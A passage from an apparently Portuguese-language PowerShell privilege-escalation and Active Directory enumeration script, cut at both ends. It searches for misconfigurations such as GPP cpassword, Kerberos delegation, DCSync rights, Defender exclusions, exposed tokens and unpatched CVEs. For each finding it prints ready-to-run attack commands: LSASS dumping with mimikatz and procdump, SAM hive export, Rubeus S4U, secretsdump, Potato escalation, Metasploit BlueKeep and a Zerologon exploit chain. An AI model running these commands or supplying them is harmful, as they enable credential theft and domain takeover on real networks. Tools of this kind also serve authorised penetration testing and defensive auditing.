        $rs = LDAP-Search "(&(objectCategory=user)(userAccountControl:1.2.840.113556.1.4.803:=65536)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))" @("sAMAccountName")
        if ($rs.Count -gt 0) {
            W-Med "$($rs.Count) conta(s) com senha que nao expira:"
            $rs | Select-Object -First 20 | ForEach-Object { W-Data $_.Properties["samaccountname"][0] }
        }
    } catch { W-Info "Erro contas sem expiracao: $_" }

    W-Sub "GPO Password em SYSVOL (cpassword)"
    try {
        $sysvol = "\\$($domain.Name)\SYSVOL\$($domain.Name)\Policies"
        if (Test-Path $sysvol) {
            Get-ChildItem $sysvol -Recurse -Include "Groups.xml","Services.xml","Scheduledtasks.xml","Printers.xml","Datasources.xml" -ErrorAction SilentlyContinue |
            ForEach-Object {
                $content = Get-Content $_.FullName -ErrorAction SilentlyContinue
                $hits    = $content | Where-Object { $_ -match "cpassword=" -and $_ -notmatch 'cpassword=""' }
                if ($hits) {
                    W-Crit "cpassword (GPP) em $($_.FullName):"
                    $hits | ForEach-Object { W-Data $_ }
                    W-Data "Decriptar: python3 -c `"import base64,hashlib; from Crypto.Cipher import AES; ...`" ou gpp-decrypt"
                }
            }
        }
    } catch { W-Info "Erro SYSVOL: $_" }

    W-Sub "ACLs AD — GenericAll/WriteDACL sobre grupos privilegiados"
    try {
        $groups = @("Domain Admins","Enterprise Admins","Schema Admins","Administrators","Account Operators","Backup Operators","DNSAdmins")
        foreach ($gn in $groups) {
            $s = New-Object System.DirectoryServices.DirectorySearcher
            $s.SearchRoot = [ADSI]"LDAP://$domainDN"
            $s.Filter = "(&(objectCategory=group)(name=$gn))"
            $r = $null
            try { $r = $s.FindOne() } finally { $s.Dispose() }
            if ($r) {
                $ge = $r.GetDirectoryEntry()
                $ge.ObjectSecurity.Access | Where-Object {
                    $myIds -contains $_.IdentityReference.Value -and
                    $_.ActiveDirectoryRights -match "GenericAll|WriteDacl|WriteOwner|GenericWrite"
                } | ForEach-Object { W-Crit "ACL PERIGOSA: conta atual tem '$($_.ActiveDirectoryRights)' sobre '$gn'" }
                $ge.Dispose()
            }
        }
    } catch { W-Info "Erro ACLs AD: $_" }

    W-Sub "Unconstrained Delegation — TRUSTED_FOR_DELEGATION"
    try {
        # UAC flag 0x80000 = TRUSTED_FOR_DELEGATION
        $rs = LDAP-Search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288)(!(userAccountControl:1.2.840.113556.1.4.803:=8192)))" @("sAMAccountName","operatingSystem")
        if ($rs.Count -gt 0) {
            W-Crit "Unconstrained Delegation: $($rs.Count) computador(es) — TGTs de qualquer usuario sao cacheados aqui:"
            $rs | ForEach-Object { W-Data "  $($_.Properties['samaccountname'][0]) [$($_.Properties['operatingsystem'][0])]" }
            W-Data "Explorar: Rubeus.exe monitor /interval:5 (enquanto admin se autentica)"
        } else { W-Ok "Nenhum computador com Unconstrained Delegation (exceto DCs)" }
    } catch { W-Info "Erro Unconstrained Delegation: $_" }

    W-Sub "Constrained Delegation — msDS-AllowedToDelegateTo (S4U2Proxy)"
    try {
        $rs = LDAP-Search "(&(|(objectCategory=user)(objectCategory=computer))(msDS-AllowedToDelegateTo=*))" @("sAMAccountName","msDS-AllowedToDelegateTo","userAccountControl")
        if ($rs.Count -gt 0) {
            W-High "Constrained Delegation: $($rs.Count) conta(s):"
            $rs | ForEach-Object {
                $n   = $_.Properties["samaccountname"][0]
                $svs = $_.Properties["msds-allowedtodelegateto"] -join " | "
                # UAC 0x1000000 = TRUSTED_TO_AUTH_FOR_DELEGATION (Protocol Transition)
                $uac = if ($_.Properties["useraccountcontrol"].Count -gt 0) { try { [int64]$_.Properties["useraccountcontrol"][0] } catch { 0 } } else { 0 }
                $proto = ($uac -band 0x1000000) -ne 0
                if ($proto) { W-Crit "  $n — Protocol Transition (qualquer usuario) -> $svs" }
                else        { W-High "  $n — Kerberos only -> $svs" }
            }
        } else { W-Ok "Nenhuma conta com Constrained Delegation" }
    } catch { W-Info "Erro Constrained Delegation: $_" }

    W-Sub "Resource-Based Constrained Delegation (RBCD)"
    try {
        $rs = LDAP-Search "(&(|(objectCategory=user)(objectCategory=computer))(msDS-AllowedToActOnBehalfOfOtherIdentity=*))" @("sAMAccountName")
        if ($rs.Count -gt 0) {
            W-Crit "RBCD configurado em $($rs.Count) objeto(s) — potencial privesc via S4U2Self:"
            $rs | ForEach-Object { W-Data "  $($_.Properties['samaccountname'][0])" }
            W-Data "Explorar: Rubeus.exe s4u /user:<machine$> /rc4:<hash> /impersonateuser:Administrator /msdsspn:<target>"
        } else { W-Ok "Nenhum objeto com RBCD configurado" }
    } catch { W-Info "Erro RBCD: $_" }

    W-Sub "DCSync — contas com direitos de replicacao"
    try {
        $domainEntry = [ADSI]"LDAP://$domainDN"
        $sd = $domainEntry.ObjectSecurity
        # DS-Replication-Get-Changes-All = {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}
        $replGuid = [Guid]"1131f6ad-9c07-11d1-f79f-00c04fc2dcd2"
        $sd.Access | Where-Object {
            $_.ObjectType -eq $replGuid -and
            $_.IdentityReference.Value -notmatch "SYSTEM|Domain Controllers|Enterprise Domain Controllers|Administrators"
        } | ForEach-Object {
            W-Crit "DCSync: '$($_.IdentityReference)' tem DS-Replication-Get-Changes-All — dump NTDS possivel!"
            W-Data "Ferramenta: impacket-secretsdump -just-dc $($domain.Name)/$($_.IdentityReference)"
        }
    } catch { W-Info "Erro DCSync: $_" }

    W-Sub "GPO — Write access para conta atual"
    try {
        $rs = LDAP-Search "(objectClass=groupPolicyContainer)" @("displayName","gPCFileSysPath","nTSecurityDescriptor")
        $rs | ForEach-Object {
            $gpoName = $_.Properties["displayname"][0]
            $gpoPath = $_.Properties["gpcfilesyspath"][0]
            try {
                $ge = $_.GetDirectoryEntry()
                $ge.ObjectSecurity.Access | Where-Object {
                    $myIds -contains $_.IdentityReference.Value -and
                    $_.ActiveDirectoryRights -match "GenericAll|WriteDacl|WriteOwner|GenericWrite|CreateChild"
                } | ForEach-Object {
                    W-Crit "GPO Write: conta atual tem '$($_.ActiveDirectoryRights)' sobre GPO '$gpoName' ($gpoPath)"
                    W-Data "Explorar: SharpGPOAbuse --AddComputerScript/--AddUserScript"
                }
            } catch {}
            # Verificar SYSVOL path
            if ($gpoPath -and (Test-Path $gpoPath) -and (Find-WritablePath $gpoPath)) {
                W-Crit "GPO SYSVOL gravavel: $gpoPath — modificar scripts de startup/logon"
            }
        }
    } catch { W-Info "Erro GPO Write: $_" }

    W-Sub "Trusts de dominio — SIDHistory e transitividade"
    try {
        $trusts = $domain.GetAllTrustRelationships()
        if ($trusts.Count -gt 0) {
            foreach ($t in $trusts) {
                $dir  = $t.TrustDirection
                $type = $t.TrustType
                W-Info "Trust: $($t.TargetName) | Dir: $dir | Tipo: $type"
                if ($type -eq "Forest" -and $dir -match "Bidirectional") {
                    W-High "Forest trust bidirecional com $($t.TargetName) — SIDHistory filtering verificar"
                }
                if ($type -eq "External") {
                    W-Med "Trust externo com $($t.TargetName) — SID filtering ativo por default?"
                }
            }
            # Verificar SIDFiltering desabilitado (quarantine off)
            $rs = LDAP-Search "(&(objectClass=trustedDomain)(!(trustAttributes:1.2.840.113556.1.4.803:=64)))" @("name","trustAttributes","trustDirection")
            $rs | ForEach-Object {
                W-High "Trust '$($_.Properties["name"][0])' sem SID Filtering (quarantine off) — SIDHistory abuse possivel"
            }
        } else { W-Ok "Sem trusts de dominio" }
    } catch { W-Info "Erro Trusts: $_" }

    W-Sub "noPac / Sam-the-Admin — CVE-2021-42278/42287"
    try {
        # Verificar se maquineAccountQuota > 0 (qualquer user pode adicionar computadores)
        $dom = [ADSI]"LDAP://$domainDN"
        $quota = $dom.Properties["ms-DS-MachineAccountQuota"][0]
        if ([int]$quota -gt 0) {
            W-High "ms-DS-MachineAccountQuota=$quota — user comum pode criar contas de maquina (noPac pre-req)"
        }
        # Verificar se schema permite samAccountName == DC sem $
        $rs = LDAP-Search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=8192))" @("sAMAccountName","dNSHostName")
        $rs | ForEach-Object {
            $sam = $_.Properties["samaccountname"][0]
            if ($sam -notmatch '\$$') {
                W-Crit "CVE-2021-42278: DC '$sam' sem trailing dollar — sAMAccountName spoofing possivel!"
            }
        }
    } catch { W-Info "Erro noPac check: $_" }

    W-Sub "LAPS — Local Administrator Password Solution"
    try {
        # LAPS v1: ms-Mcs-AdmPwdExpirationTime no schema; LAPS v2: msLAPS-PasswordExpirationTime
        # Bind ADSI lanca COMException se o objeto de schema nao existir — cada lookup
        # tem try/catch proprio para nao confundir "LAPS ausente" com erro de conexao
        $schemaNC = ([ADSI]"LDAP://RootDSE").schemaNamingContext[0]

        $lapsV1 = $null
        try { $lapsV1 = ([ADSI]"LDAP://CN=ms-Mcs-AdmPwd,$schemaNC").distinguishedName } catch {}
        $lapsV2 = $null
        try { $lapsV2 = ([ADSI]"LDAP://CN=msLAPS-Password,$schemaNC").distinguishedName } catch {}

        $hasLapsV1 = [bool]($lapsV1 -and $lapsV1 -ne "")
        $hasLapsV2 = [bool]($lapsV2 -and $lapsV2 -ne "")

        if (-not $hasLapsV1 -and -not $hasLapsV2) {
            W-High "LAPS nao instalado no schema AD — senhas de admin local provavelmente identicas em todas as maquinas"
        } else {
            $ver = if ($hasLapsV2) { "v2 (Windows LAPS)" } elseif ($hasLapsV1) { "v1 (Legacy LAPS)" } else { "" }
            W-Ok "LAPS $ver presente no schema"

            # Maquinas SEM LAPS configurado (ms-Mcs-AdmPwdExpirationTime ausente/nulo)
            $lapsAttr = if ($hasLapsV2) { "msLAPS-PasswordExpirationTime" } else { "ms-Mcs-AdmPwdExpirationTime" }
            $noLaps = LDAP-Search "(&(objectCategory=computer)(!(${lapsAttr}=*)))" @("cn","dNSHostName") 500
            if ($noLaps.Count -gt 0) {
                W-Med "LAPS configurado mas $($noLaps.Count) computador(es) sem LAPS:"
                $noLaps | Select-Object -First 10 | ForEach-Object {
                    W-Data "$($_.Properties['cn'][0])"
                }
            }
            # Verificar se conta atual pode ler senha LAPS de alguma maquina
            $readable = LDAP-Search "(&(objectCategory=computer)(${lapsAttr}=*))" @("cn",$lapsAttr) 50
            $readable | ForEach-Object {
                $exp = $_.Properties[$lapsAttr.ToLower()]
                if ($exp -and $exp.Count -gt 0 -and $exp[0]) {
                    W-Crit "Conta atual pode ler LAPS de: $($_.Properties['cn'][0]) — senha expira $($exp[0])"
                }
            }
        }
    } catch { W-Info "Erro LAPS: $_" }

    W-Sub "AD Tiering — separacao Tier 0 / 1 / 2"
    try {
        # Tier 0 = Domain Admins / Enterprise Admins / Schema Admins / krbtgt
        $tier0Groups = @("Domain Admins","Enterprise Admins","Schema Admins","Administrators")
        $tier0Members = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
        $tier0Groups | ForEach-Object {
            $r = LDAP-Search "(&(objectCategory=group)(name=$_))" @("member")
            $r | ForEach-Object {
                $_.Properties["member"] | ForEach-Object { $tier0Members.Add($_) | Out-Null }
            }
        }

        # Verificar se admins Tier 0 tambem aparecem como admins locais em workstations (via GPO/AdminSDHolder)
        $tier0Accounts = LDAP-Search "(&(objectCategory=person)(adminCount=1))" @("sAMAccountName","lastLogon","userAccountControl")
        $enabledTier0 = $tier0Accounts | Where-Object {
            $uac = try { [int64]$_.Properties["useraccountcontrol"][0] } catch { 0 }
            -not ($uac -band 2)   # bit 2 = disabled
        }
        W-Info "Contas Tier 0 (adminCount=1) ativas: $($enabledTier0.Count)"

        # Contas Tier 0 com logon recente em maquinas fora do Tier 0 (via lastLogon)
        # Heuristica: conta de DA com logon nos ultimos 30 dias em horario comercial = possivel uso em workstation
        $recent = $enabledTier0 | Where-Object {
            $ll = try { [int64]$_.Properties["lastlogon"][0] } catch { 0 }
            $ll -gt 0 -and ([datetime]::FromFileTime($ll)) -gt (Get-Date).AddDays(-30)
        }
        if ($recent.Count -gt 0) {
            W-High "Contas Tier 0 com logon recente (<30d) — risco de exposicao de credenciais fora de PAW:"
            $recent | Select-Object -First 5 | ForEach-Object {
                $ll = [datetime]::FromFileTime([int64]$_.Properties["lastlogon"][0])
                W-Data "$($_.Properties['samaccountname'][0]) — ultimo logon: $($ll.ToString('yyyy-MM-dd HH:mm'))"
            }
        } else { W-Ok "Nenhuma conta Tier 0 com logon nos ultimos 30 dias" }

        # Verificar se existe OU de Tier separada (sinal de tiering implementado)
        $tierOU = LDAP-Search "(&(objectCategory=organizationalUnit)(|(name=Tier0)(name=Tier 0)(name=PAW)(name=Privileged)))" @("distinguishedName")
        if ($tierOU.Count -gt 0) {
            W-Ok "OUs de Tier/PAW encontradas ($($tierOU.Count)) — modelo de tiering detectado"
            $tierOU | Select-Object -First 3 | ForEach-Object { W-Data $_.Properties["distinguishedname"][0] }
        } else {
            W-Med "Nenhuma OU de Tier/PAW detectada — modelo de tiering AD possivelmente ausente"
        }
    } catch { W-Info "Erro AD Tiering: $_" }
}

# ─── MODULO: CONTAINERS ──────────────────────────────────────────────────────

function Invoke-ContainersChecks {
    W-Sec "CONTAINERS & VIRTUALIZACAO"

    W-Sub "Hyper-V Administrators"
    try {
        $m = Get-LocalGroupMember "Hyper-V Administrators" -ErrorAction Stop
        if ($m) {
            W-High "Hyper-V Administrators tem membros (equivale a admin local via VM worker process):"
            $m | ForEach-Object { W-Data "$($_.Name) [$($_.ObjectClass)]" }
        } else { W-Ok "Hyper-V Administrators: vazio" }
    } catch { W-Info "Erro Hyper-V: $_" }

    W-Sub "Ambiente virtualizado"
    try {
        $bios = Get-CimInstance Win32_BIOS
        $cs   = if ($script:_CsInfo) { $script:_CsInfo } else { Get-CimInstance Win32_ComputerSystem }
        $str  = "$($bios.SMBIOSBIOSVersion) $($cs.Model) $($cs.Manufacturer)"
        $match = @("VBOX","VMWARE","VIRTUAL","HYPER-V","KVM","XEN","QEMU","BOCHS","INNOTEK") | Where-Object { $str -match $_ }
        if ($match) { W-Info "VM detectada: $($cs.Manufacturer) / $($cs.Model)" }
        else        { W-Ok "Sem indicadores de virtualizacao" }
    } catch {}

    W-Sub "WSL2"
    try {
        $wsl = wsl --list --verbose 2>&1
        if ($LASTEXITCODE -eq 0) {
            W-Med "WSL instalado:"
            $wsl | Where-Object { $_ -match "\S" } | ForEach-Object { W-Data $_ }
            Get-ChildItem "C:\Users\*\AppData\Local\Packages\*CanonicalGroup*\LocalState\rootfs\home" | ForEach-Object {
                W-Med "WSL home: $($_.FullName)"
                if (Test-Path "$($_.FullName)\.ssh") { W-High "SSH keys em home WSL: $($_.FullName)\.ssh" }
                $bh = Get-Content "$($_.FullName)\.bash_history" -TotalCount 200 -ErrorAction SilentlyContinue
                $bh | Where-Object { $_ -match "password|sudo|ssh|token|secret" } |
                Select-Object -First 5 | ForEach-Object { W-High "Bash hist WSL: $_" }
            }
        } else { W-Ok "WSL nao instalado" }
    } catch {}

    W-Sub "Docker Desktop"
    try {
        $dc = Get-Command docker -ErrorAction Stop
        W-Info "Docker: $($dc.Source)"
        $ps = docker ps --format "table {{.Names}}\t{{.Image}}\t{{.Mounts}}" 2>&1
        if ($ps -notmatch "Cannot connect|error") {
            $ps | ForEach-Object { W-Data $_ }
            $ps | Where-Object { $_ -match "C:\\|/c/|/host" } |
            ForEach-Object { W-Crit "Container com volume do host montado: $_" }
        }
        $dcfg = "$env:USERPROFILE\.docker\config.json"
        if (Test-Path $dcfg) {
            $cfg = Get-Content $dcfg | ConvertFrom-Json
            $regs = @($cfg.auths.PSObject.Properties)
            if ($regs.Count -gt 0) {
                W-High "Docker: $($regs.Count) registry credential(s) em $dcfg"
                $regs | ForEach-Object { W-Data $_.Name }
            }
        }
    } catch { W-Ok "Docker nao encontrado" }

    W-Sub "Kubernetes (kubectl)"
    try {
        $kc = Get-Command kubectl -ErrorAction Stop
        W-Info "kubectl: $($kc.Source)"
        $kubeConfig = "$env:USERPROFILE\.kube\config"
        if (Test-Path $kubeConfig) {
            W-High "kubeconfig: $kubeConfig"
            kubectl config get-contexts 2>&1 | ForEach-Object { W-Data $_ }
        }
    } catch { W-Ok "kubectl nao encontrado" }
}

# ─── MODULO: WINDOWS MODERNO ─────────────────────────────────────────────────

function Invoke-ModernChecks {
    W-Sec "WINDOWS MODERNO — Checks Avancados"

    W-Sub "Defender — exclusoes de scan"
    try {
        $p = Get-MpPreference -ErrorAction Stop
        if ($p.ExclusionPath) {
            W-Crit "$($p.ExclusionPath.Count) pasta(s) excluida(s) — dropar payloads aqui:"
            $p.ExclusionPath | ForEach-Object { W-Data $_ }
        } else { W-Ok "Sem exclusoes de pasta no Defender" }
        if ($p.ExclusionProcess) {
            W-High "Processos excluidos: $($p.ExclusionProcess -join ', ')"
        }
        if ($p.ExclusionExtension) {
            W-High "Extensoes excluidas: $($p.ExclusionExtension -join ', ')"
        }
        if ($p.DisableRealtimeMonitoring) { W-Crit "Defender Real-time Protection DESATIVADO!" }
        if ($p.DisableIOAVProtection)     { W-High "Defender IOAV (download scan) desativado" }
    } catch { W-Info "Defender exclusions (requer admin): $_" }

    W-Sub "Token — privileges perigosos"
    $privs = @(
        @{ N="SeImpersonatePrivilege";       S="CRIT"; D="Potato attacks → SYSTEM (PrintSpoofer, GodPotato)";
           H="PrintSpoofer.exe -i -c cmd  |  GodPotato.exe -cmd 'cmd /c whoami'" },
        @{ N="SeDebugPrivilege";             S="CRIT"; D="dump LSASS, injecao em processos SYSTEM";
           H=".\mimikatz.exe 'privilege::debug' 'sekurlsa::logonpasswords' exit  |  .\procdump.exe -ma lsass.exe lsass.dmp" },
        @{ N="SeBackupPrivilege";            S="CRIT"; D="dump SAM/SYSTEM/NTDS.dit sem ser admin";
           H="reg save HKLM\SAM sam.hive & reg save HKLM\SYSTEM sys.hive  |  robocopy /b C:\Windows\NTDS . ntds.dit" },
        @{ N="SeRestorePrivilege";           S="CRIT"; D="sobrescrever qualquer arquivo do sistema";
           H="Sobrescrever binario de servico: copy /y payload.exe C:\Windows\System32\<svc>.exe" },
        @{ N="SeLoadDriverPrivilege";        S="CRIT"; D="carregar driver malicioso → kernel";
           H=".\eoploaddriver.exe System\CurrentControlSet\<nome> C:\payload.sys  |  Capcom.sys EoP" },
        @{ N="SeCreateTokenPrivilege";       S="CRIT"; D="criar token com qualquer privilegio";
           H=".\CreateToken.exe  (token com SE_PRIVILEGE_ENABLED para SYSTEM)" },
        @{ N="SeTcbPrivilege";               S="CRIT"; D="equivalente a SYSTEM";
           H="LsaLogonUser com SE_TCB_PRIVILEGE — criar logon session com SID SYSTEM" },
        @{ N="SeTakeOwnershipPrivilege";     S="HIGH"; D="tomar posse de arquivos do sistema";
           H="takeown /f C:\Windows\System32\<alvo>.exe & icacls ... /grant %username%:F" },
        @{ N="SeAssignPrimaryTokenPrivilege"; S="HIGH"; D="similar a SeImpersonatePrivilege";
           H="Combinado com SeIncreaseQuotaPrivilege: CreateProcessAsUser para escalar" },
        @{ N="SeRelabelPrivilege";           S="HIGH"; D="modificar labels de integridade";
           H="Rebaixar label de High para Low e sobrescrever objetos protegidos" },
        @{ N="SeEnableDelegationPrivilege";  S="HIGH"; D="configurar delegacao Kerberos irrestrita";
           H="Set-ADComputer -TrustedForDelegation \$true — requer conta no dominio" },
        @{ N="SeManageVolumePrivilege";      S="HIGH"; D="modificar volumes diretamente (bypass permissions)";
           H="Acesso direto ao volume via CreateFile \\.\C: — ler qualquer setor do disco" }
    )
    # Executar whoami uma unica vez — resultados usados tambem em W-Sub "Tokens de acesso" abaixo
    $whoamiPriv = whoami /priv 2>&1
    $whoamiAll  = whoami /all  2>&1
    foreach ($p in $privs) {
        $line = $whoamiPriv | Where-Object { $_ -match [regex]::Escape($p.N) }
        if ($line -and $line -match "Enabled") {
            if ($p.S -eq "CRIT") { W-Crit "$($p.N) ATIVO — $($p.D)" }
            else                  { W-High "$($p.N) ATIVO — $($p.D)" }
            if ($p.H) { W-Hint $p.H }
        } elseif ($line -and $line -match "Disabled") {
            W-Med "$($p.N) presente mas desabilitado (pode ser reabilitado)"
        }
    }

    W-Sub "WMI Event Subscriptions (backdoors)"
    try {
        $filters   = @(Get-CimInstance -Namespace root/subscription -ClassName __EventFilter   -ErrorAction Stop)
        $consumers = @(Get-CimInstance -Namespace root/subscription -ClassName __EventConsumer  -ErrorAction Stop)
        if ($filters.Count -gt 0 -or $consumers.Count -gt 0) {
            W-Crit "WMI Subscriptions encontradas — backdoor/persistencia detectada!"
            $filters   | ForEach-Object { W-Data "[Filter]   $($_.Name) : $($_.Query)" }
            $consumers | ForEach-Object {
                $cmd = if ($_.CommandLineTemplate) { $_.CommandLineTemplate } else { $_.ScriptText }
                W-Data "[Consumer] $($_.Name) : $cmd"
            }
        } else { W-Ok "Nenhuma WMI Subscription" }
    } catch { W-Info "Erro WMI: $_" }

    W-Sub "AppLocker — regras com paths graváveis"
    try {
        $policy = Get-AppLockerPolicy -Effective -ErrorAction Stop
        $found  = $false
        foreach ($coll in $policy.RuleCollections) {
            foreach ($rule in $coll) {
                if ($rule -is [Microsoft.Security.ApplicationId.PolicyManagement.PolicyModel.FilePathRule]) {
                    $rule.Conditions | ForEach-Object {
                        $p = $_.Path
                        if ($p -match "C:\\Users|C:\\Temp|C:\\Windows\\Temp|C:\\ProgramData") {
                            W-High "AppLocker permite execucao em path gravavel: $p"
                            $found = $true
                        }
                    }
                }
            }
        }
        if (-not $found) { W-Ok "AppLocker sem regras em paths graváveis" }
    } catch { W-Info "AppLocker nao configurado: $_" }

    W-Sub "COM Objects — binarios graváveis (terceiros, sem Microsoft/Windows)"
    if ($Fast) { W-Info "COM Objects: pulado (-Fast ativo)" }
    else { try {
        if (-not (Test-Path HKCR:)) {
            New-PSDrive -Name HKCR -PSProvider Registry -Root HKEY_CLASSES_ROOT | Out-Null
        }
        $found = $false
        # Filtrar CLSIDs cujo InprocServer32/LocalServer32 nao aponta para system32/SysWOW64/WinSxS
        # Terceiros sao os alvos relevantes; Microsoft nao e gravavel em condicoes normais
        Get-ChildItem "HKCR:\CLSID" -ErrorAction SilentlyContinue | ForEach-Object {
            $clsid = $_
            foreach ($serverKey in @("LocalServer32","InprocServer32")) {
                $sk = "$($clsid.PSPath)\$serverKey"
                if (Test-Path $sk) {
                    $exe = (Get-ItemProperty $sk -ErrorAction SilentlyContinue)."(default)"
                    if ($exe -and $exe -notmatch 'system32|SysWOW64|WinSxS|\\Windows\\') {
                        $ep = if ($exe -match '^"([^"]+)"') { $Matches[1] } else { ($exe -split '\s+')[0] }
                        if ($ep -and (Test-Path $ep) -and (Find-WritablePath $ep)) {
                            W-High "COM gravavel: CLSID=$($clsid.PSChildName) [$serverKey] | $ep"
                            $found = $true
                        }
                    }
                }
            }
        }
        if (-not $found) { W-Ok "COM objects: sem binario gravavel de terceiros" }
    } catch { W-Info "Erro COM: $_" } }

    W-Sub "Named Pipes — impersonation e pipes suspeitos"
    try {
        $pipes = [System.IO.Directory]::GetFiles("\\.\pipe\")
        W-Info "$($pipes.Count) named pipes encontrados"
        # Pipes que permitem impersonation sem autenticacao (nomes de servicos criticos)
        $critPipes = $pipes | Where-Object { $_ -match "sql|admin|priv|system|lsa|sam|wkssvc|srvsvc|ntsvcs|msdtc|netlogon|spoolss|epmapper" }
        $critPipes | ForEach-Object { W-Med "Pipe critico acessivel (possivel impersonation): $_" }
        # Pipes sem prefixo de servico conhecido — podem ser criados por software vulneravel
        $unknownPipes = $pipes | Where-Object { $_ -notmatch "^\\\\\.\\pipe\\(PIPE|lsass|lsarpc|samr|netlogon|wkssvc|srvsvc|winreg|spoolss|epmapper|IPCPATH|ntsvcs|eventlog|InitShutdown|protected_storage|seclogon|scerpc|browser|drsuapi|netdfs)" } |
                        Select-Object -First 10
        if ($unknownPipes) {
            W-Info "Outros pipes (primeiros 10):"
            $unknownPipes | ForEach-Object { W-Data $_ }
        }
    } catch { W-Info "Erro pipes: $_" }

    W-Sub "Registro — UAC e politicas"
    try {
        $uac = (Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" -Name "EnableLUA" -ErrorAction Stop).EnableLUA
        if ($uac -eq 0) { W-Crit "UAC DESATIVADO!" }
        else            { W-Ok "UAC ativo (EnableLUA=$uac)" }
    } catch { W-Med "UAC: nao foi possivel verificar EnableLUA" }

    try {
        $consentPrompt = (Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" -Name "ConsentPromptBehaviorAdmin" -ErrorAction Stop).ConsentPromptBehaviorAdmin
        if ($consentPrompt -eq 0) { W-High "ConsentPromptBehaviorAdmin=0 — UAC nunca pede confirmacao para admins" }
    } catch {}

    W-Sub "Tokens de acesso — grupos de alto privilegio"
    try {
        $groupLines = $whoamiAll | Where-Object { $_ -match "\\|S-1-" }
        @("S-1-5-32-544","S-1-5-18","Domain Admins","Enterprise Admins","Schema Admins","Backup Operators","Print Operators") |
        ForEach-Object {
            $pat = $_
            if ($groupLines | Where-Object { $_ -match [regex]::Escape($pat) }) {
                W-High "Token: membro de grupo privilegiado: $pat"
            }
        }
    } catch {}

    W-Sub "Tokens de aplicacoes (Teams/Slack/Outlook)"
    $tokenPaths = @(
        "$env:APPDATA\Microsoft\Teams\Local Storage\leveldb",
        "$env:APPDATA\Microsoft\Teams\Cookies",
        "$env:APPDATA\Slack\storage",
        "$env:LOCALAPPDATA\Microsoft\Office\16.0\Lync\sip_*\main.db",
        "$env:APPDATA\Microsoft\Protect"
    )
    foreach ($tp in $tokenPaths) {
        try {
            $items = Get-ChildItem $tp -Recurse -ErrorAction Stop -Force | Where-Object { $_.Length -gt 0 }
            if ($items) {
                W-High "Tokens/dados de aplicacao encontrados: $tp ($($items.Count) arquivos)"
            }
        } catch {}
    }
    # Cookies do Edge/Chrome que podem conter tokens SSO
    $browserCookieDirs = @(
        "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Network\Cookies",
        "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Network\Cookies",
        "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data\Default\Network\Cookies"
    )
    foreach ($cd in $browserCookieDirs) {
        if (Test-Path $cd) { W-Med "Cookies de navegador acessiveis (tokens SSO/SAML): $cd" }
    }
}

# ─── CVE CHECKS ──────────────────────────────────────────────────────────────
function Invoke-CVEChecks {
    W-Sec "CVE — Vulnerabilidades Conhecidas (2019-2026)"

    # Reutiliza cache global — Get-HotFix e Win32_OperatingSystem ja foram coletados na inicializacao
    $osBuild  = if ($script:_OsInfo) { try { [int]$script:_OsInfo.BuildNumber } catch { 0 } } else { 0 }
    $hkSet    = $script:_HkSet
    $inDomain = Test-Domain

    # Guard: se build nao detectado (0), pular checks dependentes de build — evita falso positivo
    $buildKnown = ($osBuild -gt 0)

    # ── 2019 ─────────────────────────────────────────────────────────────────
    W-Sub "2019 — BlueKeep (RDP RCE pre-auth)"
    # BlueKeep: somente Windows 7 (7601) e Server 2008 (6001-6003) — Win8+ NAO afetado
    if ($buildKnown -and $osBuild -in @(6001,6002,6003,7601)) {
        $rdpOn = try { (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server" -Name "fDenyTSConnections" -EA Stop).fDenyTSConnections -eq 0 } catch { $true }
        if ($rdpOn -and -not $hkSet.Contains("KB4499175") -and -not $hkSet.Contains("KB4499167") -and -not $hkSet.Contains("KB4499149")) {
            W-Crit "CVE-2019-0708 (BlueKeep) — Build $osBuild + RDP ativo + sem patch — RCE pre-auth unauthenticated via RDP"
            W-Hint "msfconsole -x 'use exploit/windows/rdp/cve_2019_0708_bluekeep_rce; set RHOSTS <target>; run'"
        } else { W-Ok "CVE-2019-0708 (BlueKeep): RDP desabilitado ou patch aplicado" }
    } elseif ($buildKnown) {
        W-Ok "CVE-2019-0708 (BlueKeep): build $osBuild nao afetado (somente Win7 / Server 2008)"
    }

    # ── 2020 ─────────────────────────────────────────────────────────────────
    W-Sub "2020 — SMBGhost / Zerologon"
    # SMBGhost: somente Win10 1903/1909 (builds 18362/18363) — NAO afeta outros builds
    if ($buildKnown -and $osBuild -in @(18362,18363) -and -not $hkSet.Contains("KB4551762")) {
        W-Crit "CVE-2020-0796 (SMBGhost) — Build $osBuild sem KB4551762 — RCE pre-auth via SMBv3 compressao"
        W-Hint "nmap -p445 --script smb-vuln-cve2020-0796  |  python3 CVE-2020-0796.py <alvo>"
    } elseif ($buildKnown -and $osBuild -in @(18362,18363)) {
        W-Ok "CVE-2020-0796 (SMBGhost): build $osBuild patchado (KB4551762 presente)"
    } elseif ($buildKnown) {
        W-Ok "CVE-2020-0796 (SMBGhost): build $osBuild nao afetado"
    }
    # Zerologon: afeta Windows Server 2008-2019 (builds 6001-17763). Win10/11 e Server 2022+ usam patches cumulativos diferentes.
    if ($buildKnown -and $inDomain -and $osBuild -le 17763 -and -not $hkSet.Contains("KB4571694") -and -not $hkSet.Contains("KB4565351") -and -not $hkSet.Contains("KB4571723")) {
        W-Crit "CVE-2020-1472 (Zerologon) — patch nao encontrado — reset de senha de DC via Netlogon sem credenciais"
        W-Hint "nxc smb <DC_ip> -u '' -p '' -M zerologon  ;  python3 cve-2020-1472-exploit.py DC01 <DC_ip>  ;  impacket-secretsdump -no-pass -just-dc <dom>/'DC01$'@<DC_ip>"
    } elseif ($buildKnown -and $osBuild -gt 17763) {
        W-Ok "CVE-2020-1472 (Zerologon): build $osBuild nao afetado por esses patches (Server 2008-2019 apenas)"
    }

    # ── 2021 ─────────────────────────────────────────────────────────────────
    W-Sub "2021 — PrintNightmare / InstallerFileTakeOver / noPac / HiveNightmare"
    try {
        $spooler = Get-Service -Name Spooler -ErrorAction Stop
        if ($spooler.Status -eq "Running") {
